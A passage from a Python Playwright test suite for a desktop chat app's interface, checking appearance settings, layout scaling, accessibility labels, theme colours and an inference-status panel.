        self.page.set_viewport_size({'width': 820, 'height': 900})
        self.page.evaluate("vernaAppearance.set({scale: '120'})")
        self.page.wait_for_timeout(100)
        fit = self.header_and_composer_fit()
        self.assertFalse(fit['overflow'], fit)
        self.assertGreaterEqual(fit['inputRem'], 12)
        # Windows text scaling on top of the in-app scale: 200% root text.
        self.page.set_viewport_size({'width': 1280, 'height': 900})
        self.page.evaluate("document.documentElement.style.setProperty('--ui-font-size', '200%')")
        self.page.wait_for_timeout(100)
        fit = self.header_and_composer_fit()
        self.assertFalse(fit['overflow'], fit)

    def test_compact_layout_follows_window_width_in_text_units(self):
        self.page.set_viewport_size({'width': 700, 'height': 900})
        self.page.evaluate("vernaAppearance.set({scale: '100'})")
        self.assertEqual(self.page.evaluate('vernaIsCompact()'), False)
        self.page.evaluate("vernaAppearance.set({scale: '120'})")
        self.assertEqual(self.page.evaluate('vernaIsCompact()'), True)
        self.assertEqual(self.page.evaluate("getComputedStyle(document.querySelector('.rail')).position"), 'fixed')
        self.page.evaluate("vernaAppearance.set({scale: '100'})")
        self.page.set_viewport_size({'width': 590, 'height': 900})
        self.page.wait_for_function('vernaIsCompact()')

    def test_appearance_preferences_apply_persist_and_reset_independently(self):
        self.page.locator('#openSettings').click()
        self.page.locator('#themePreference').select_option('sepia')
        self.page.locator('#fontPreference').select_option('serif')
        self.page.locator('#scalePreference').select_option('120')
        self.page.locator('#widthPreference').select_option('focused')
        self.assertEqual(self.page.locator('html').get_attribute('data-theme'), 'sepia')
        self.assertEqual(self.page.evaluate('getComputedStyle(document.documentElement).fontSize'), '19.2px')
        self.assertIn('Georgia', self.page.evaluate('getComputedStyle(document.body).fontFamily'))
        self.page.reload()
        self.page.evaluate("window.dispatchEvent(new Event('pywebviewready'))")
        self.page.wait_for_function('historyOffset === 130')
        self.page.locator('#settingsPageTab').click()
        for control, expected in [('themePreference', 'sepia'), ('fontPreference', 'serif'), ('scalePreference', '120'), ('widthPreference', 'focused')]:
            self.assertEqual(self.page.locator('#' + control).input_value(), expected)
        self.page.evaluate("localStorage.setItem('unrelated.preference', 'preserved')")
        self.page.locator('#resetAppearance').click()
        self.assertEqual(self.page.locator('#themePreference').input_value(), 'system')
        self.assertEqual(self.page.locator('#scalePreference').input_value(), '100')
        self.assertEqual(self.page.evaluate("localStorage.getItem('unrelated.preference')"), 'preserved')
        self.assertEqual(self.page.locator('[data-message-index]').count(), 120)
        self.assertEqual(self.errors, [])

    def test_system_theme_follows_os_but_explicit_theme_does_not(self):
        self.page.emulate_media(color_scheme='dark')
        self.page.wait_for_function("document.documentElement.dataset.theme === 'dark'")
        self.page.emulate_media(color_scheme='light')
        self.page.wait_for_function("document.documentElement.dataset.theme === 'light'")
        self.page.locator('#settingsPageTab').click()
        self.page.locator('#themePreference').select_option('sepia')
        self.page.emulate_media(color_scheme='dark')
        self.assertEqual(self.page.locator('html').get_attribute('data-theme'), 'sepia')
        self.assertEqual(self.errors, [])

    def test_malformed_preferences_fall_back_to_safe_defaults(self):
        self.page.evaluate("localStorage.setItem('verna.appearance', JSON.stringify({theme:'invalid',font:123,scale:'900',width:null}))")
        self.page.reload()
        self.page.evaluate("window.dispatchEvent(new Event('pywebviewready'))")
        self.page.wait_for_function('historyOffset === 130')
        self.page.locator('#settingsPageTab').click()
        self.assertEqual(self.page.locator('#scalePreference').input_value(), '100')
        self.assertEqual(self.page.locator('#fontPreference').input_value(), 'system')
        self.assertEqual(self.errors, [])

    def test_appearance_handles_unavailable_storage(self):
        self.page.add_init_script("Object.defineProperty(Storage.prototype, 'setItem', {value(){throw new Error('Storage blocked')}})")
        self.page.reload()
        self.page.evaluate("window.dispatchEvent(new Event('pywebviewready'))")
        self.page.wait_for_function('historyOffset === 130')
        self.page.locator('#settingsPageTab').click()
        self.page.locator('#themePreference').select_option('sepia')
        self.assertEqual(self.page.locator('html').get_attribute('data-theme'), 'sepia')
        self.assertIn('apenas nesta sessão', self.page.locator('#appearanceSaveStatus').inner_text())
        self.assertEqual(self.errors, [])

    def test_new_chat_and_settings_fit_mobile_at_large_scale(self):
        self.page.set_viewport_size({'width': 480, 'height': 800})
        self.page.locator('#convNewBtn').click()
        self.page.locator('#chatWelcome').wait_for(state='visible')
        self.page.locator('#toggleSidebar').click()
        self.page.locator('#settingsPageTab').click()
        self.page.locator('#scalePreference').select_option('120')
        self.assertTrue(self.page.locator('#themePreference').is_visible())
        self.assertTrue(self.page.evaluate("document.getElementById('settingsPage').scrollWidth <= document.getElementById('settingsPage').clientWidth"))
        out = ROOT / '.runtime/quality'
        out.mkdir(parents=True, exist_ok=True)
        self.page.screenshot(path=str(out / 'settings-mobile.png'), animations='disabled')
        self.page.locator('#chatPageTab').click()
        self.assertTrue(self.page.locator('#chatWelcome').is_visible())
        self.assertTrue(self.page.evaluate("chatScroll.scrollWidth <= chatScroll.clientWidth"))
        self.assertTrue(self.page.locator('#sendBtn').is_visible())
        self.assertEqual(self.errors, [])

    def test_welcome_and_settings_desktop_screenshots(self):
        self.page.locator('#convNewBtn').click()
        self.page.locator('#chatWelcome').wait_for(state='visible')
        self.page.locator('#settingsPageTab').click()
        self.page.locator('#themePreference').select_option('dark')
        self.page.locator('#chatPageTab').click()
        self.assertTrue(self.page.locator('#chatWelcome').is_visible())
        self.assertTrue(self.page.locator('#themePreference').is_hidden())
        out = ROOT / '.runtime/quality'
        out.mkdir(parents=True, exist_ok=True)
        self.page.screenshot(path=str(out / 'welcome-desktop.png'), animations='disabled')
        self.page.locator('#settingsPageTab').click()
        self.page.screenshot(path=str(out / 'settings-desktop.png'), animations='disabled')
        self.assertEqual(self.errors, [])

    def test_logo_uses_theme_color_and_larger_dimensions(self):
        expected = {'dark': 'rgb(172, 186, 250)', 'light': 'rgb(78, 94, 163)', 'sepia': 'rgb(134, 96, 60)'}
        # The splash may already have been removed by its startup timer.
        # Exercise the actual loaded node on a stable clone.
        self.page.evaluate("() => { const copy = bootScreen.cloneNode(true); copy.id = 'logoTest'; document.body.append(copy); }")
        for theme, color in expected.items():
            self.page.evaluate('(theme) => vernaAppearance.set({theme})', theme)
            for selector in ['.brand-logo', '#logoTest .boot-logo']:
                self.assertEqual(self.page.locator(selector).evaluate('(node) => getComputedStyle(node).backgroundColor'), color)
                self.assertIn('verna-logo.png', self.page.locator(selector).evaluate('(node) => getComputedStyle(node).maskImage'))
        self.assertEqual(self.page.locator('.brand-logo').get_attribute('aria-label'), 'Verna')
        self.assertGreaterEqual(self.page.locator('.brand-logo').bounding_box()['width'], 40)
        self.assertEqual(self.errors, [])

    def test_composer_icons_are_accessible_and_plus_has_its_own_size(self):
        for control, label in [('toolsMenuBtn', 'Anexos e modos'), ('screenBtn', 'Capturar tela'), ('voiceBtn', 'Gravar mensagem'), ('sendBtn', 'Enviar mensagem')]:
            button = self.page.locator('#' + control)
            self.assertEqual(button.get_attribute('aria-label'), label)
            self.assertEqual(button.get_attribute('title'), label)
            self.assertEqual(button.locator('svg').count(), 1)
            self.assertEqual(button.locator('svg').get_attribute('aria-hidden'), 'true')
            self.assertGreaterEqual(button.bounding_box()['width'], 44)
            self.assertGreaterEqual(button.bounding_box()['height'], 44)
        send = self.page.locator('#sendBtn').bounding_box()
        self.assertAlmostEqual(send['width'], send['height'], delta=1)
        plus = self.page.locator('#toolsMenuBtn svg').bounding_box()
        self.assertGreaterEqual(plus['width'], 24)
        self.assertGreaterEqual(plus['height'], 24)
        self.page.locator('#toolsMenuBtn').click()
        self.assertEqual(self.page.locator('#toolsMenuBtn').get_attribute('aria-expanded'), 'true')
        self.assertTrue(self.page.locator('#toolsMenu').is_visible())
        self.page.keyboard.press('Escape')
        self.assertTrue(self.page.locator('#toolsMenu').is_hidden())
        self.start_generation()
        self.page.evaluate("__finish('Done')")
        self.page.wait_for_function("!document.body.classList.contains('busy')")
        self.assertEqual(self.page.locator('#sendBtn svg').count(), 1)
        self.assertEqual(self.page.locator('#sendBtn').get_attribute('aria-label'), 'Enviar mensagem')
        self.assertEqual(self.errors, [])

    def test_voice_icon_and_labels_follow_recording_and_transcription(self):
        self.page.locator('#voiceBtn').click()
        self.page.wait_for_function("document.getElementById('voiceBtn').getAttribute('aria-label') === 'Parar gravação'")
        self.assertEqual(self.page.locator('#voiceBtn').get_attribute('aria-pressed'), 'true')
        self.assertEqual(self.page.locator('#voiceBtn svg').count(), 1)
        self.page.locator('#voiceBtn').click()
        self.page.wait_for_function("document.getElementById('voiceBtn').getAttribute('aria-label') === 'Gravar mensagem'")
        self.assertEqual(self.page.locator('#voiceBtn').get_attribute('aria-pressed'), 'false')
        self.assertEqual(self.page.locator('#voiceBtn').get_attribute('aria-busy'), 'false')
        self.assertEqual(self.page.locator('#voiceBtn svg').count(), 1)
        self.assertEqual(self.page.locator('#input').input_value(), 'Recorded voice')
        self.assertEqual(self.errors, [])

    def test_project_dropdown_options_follow_theme_and_keep_keyboard_navigation(self):
        dropdown = self.page.locator('#projectFilter')
        expected = {'dark': 'rgb(30, 34, 41)', 'light': 'rgb(241, 240, 237)', 'sepia': 'rgb(236, 227, 212)'}
        for theme, color in expected.items():
            self.page.evaluate('(theme) => vernaAppearance.set({theme})', theme)
            self.assertEqual(dropdown.locator('option').last.evaluate('(node) => getComputedStyle(node).backgroundColor'), color)
            if self.page.evaluate("CSS.supports('appearance', 'base-select')"):
                self.assertEqual(dropdown.evaluate("(node) => getComputedStyle(node, '::picker(select)').backgroundColor"), color)
        dropdown.click()
        self.page.keyboard.press('End')
        self.page.keyboard.press('Enter')
        self.assertEqual(dropdown.input_value(), '')
        self.assertEqual(self.errors, [])

    def test_composer_and_dropdown_theme_screenshots(self):
        self.page.locator('#convNewBtn').click()
        self.page.locator('#chatWelcome').wait_for(state='visible')
        out = ROOT / '.runtime/quality'
        out.mkdir(parents=True, exist_ok=True)
        for theme in ['dark', 'light', 'sepia']:
            self.page.evaluate('(theme) => vernaAppearance.set({theme})', theme)
            self.page.locator('#input').focus()
            self.page.screenshot(path=str(out / f'icons-logo-{theme}.png'), animations='disabled')
            if self.page.evaluate("CSS.supports('appearance', 'base-select')"):
                self.page.locator('#projectFilter').click()
                self.page.screenshot(path=str(out / f'project-dropdown-{theme}.png'), animations='disabled')
                self.page.keyboard.press('Escape')
        self.page.set_viewport_size({'width': 480, 'height': 800})
        self.page.locator('#toggleSidebar').click()
        self.page.evaluate("vernaAppearance.set({scale:'120'})")
        self.assertTrue(self.page.evaluate("document.getElementById('composer').scrollWidth <= document.getElementById('composer').clientWidth"))
        for control in ['toolsMenuBtn', 'screenBtn', 'voiceBtn', 'sendBtn']:
            self.assertTrue(self.page.locator('#' + control).is_visible())
        self.page.evaluate('new Promise(resolve => requestAnimationFrame(() => requestAnimationFrame(resolve)))')
        self.assertEqual(self.page.evaluate('chatScroll.scrollTop'), 0)
        self.assertLess(self.page.locator('#composer').bounding_box()['height'], 150)
        plus = self.page.locator('#toolsMenuBtn').bounding_box()
        text = self.page.locator('#input').bounding_box()
        self.assertAlmostEqual(plus['y'], text['y'], delta=5)
        self.page.screenshot(path=str(out / 'composer-icons-mobile.png'), animations='disabled')
        self.assertEqual(self.errors, [])

    def test_inference_panel_names_the_strata_backend(self):
        self.page.evaluate("""() => {
          const original=pywebview.api.status_inferencia;
          pywebview.api.status_inferencia=async()=>({...await original(), backend:'strata'});
        }""")
        self.page.locator('#openInference').click()
        self.page.wait_for_function('document.getElementById("inferenceMetrics").textContent.includes("Motor Strata")')
        self.assertNotIn('llama.cpp', self.page.locator('#inferenceMetrics').inner_text())
        self.assertEqual(self.errors, [])

    def test_inference_panel_displays_measured_request_values(self):
        self.page.locator('#openInference').click()
        self.page.wait_for_function('document.getElementById("inferenceMetrics").textContent.includes("100 / 20")')
        self.assertIn('250 ms', self.page.locator('#inferenceMetrics').inner_text())
        self.assertIn('Motor llama.cpp', self.page.locator('#inferenceMetrics').inner_text())
        self.assertIn('carregamento sob demanda', self.page.locator('#inferenceMetrics').inner_text())
        self.assertIn('20.00', self.page.locator('#inferenceMetrics').inner_text())

    def test_inference_panel_shows_runtime_context_quantization_and_memory(self):
        self.page.evaluate('''() => {
          const original=pywebview.api.status_inferencia;
          pywebview.api.status_inferencia=async()=>({...await original(),
            runtime:{loaded:true,context_window:32768,quantization:'Q4_K_M',runner_ram:2147483648,
                     imatrix:{file:'imatrix.gguf',dataset:'calib_train.txt',entries:392,chunks:27873,companion:'imatrix.gguf'}},
            memory:{ram_used:8589934592,ram_total:34359738368,vram_used:0,vram_total:17179869184}});
        }''')
        self.page.locator('#openInference').click()
        self.page.wait_for_function('document.getElementById("inferenceMetrics").textContent.includes("Q4_K_M")')
        metrics=self.page.locator('#inferenceMetrics').inner_text()
        for expected in ('32768 tokens','Q4_K_M','8.00 GiB','32.00 GiB','0.00 GiB','16.00 GiB','2.00 GiB','Carregado','Aplicada na quantização · calib_train.txt · 27873 chunks · 392 tensores · imatrix.gguf na pasta do modelo'):
            self.assertIn(expected,metrics)
        self.assertEqual(self.errors,[])
        self.assertEqual(self.errors, [])

from tests.inference_isolation import isolate_module  # noqa: E402  (unittest-proof isolation)

isolate_module(globals())


if __name__ == '__main__':
    unittest.main()
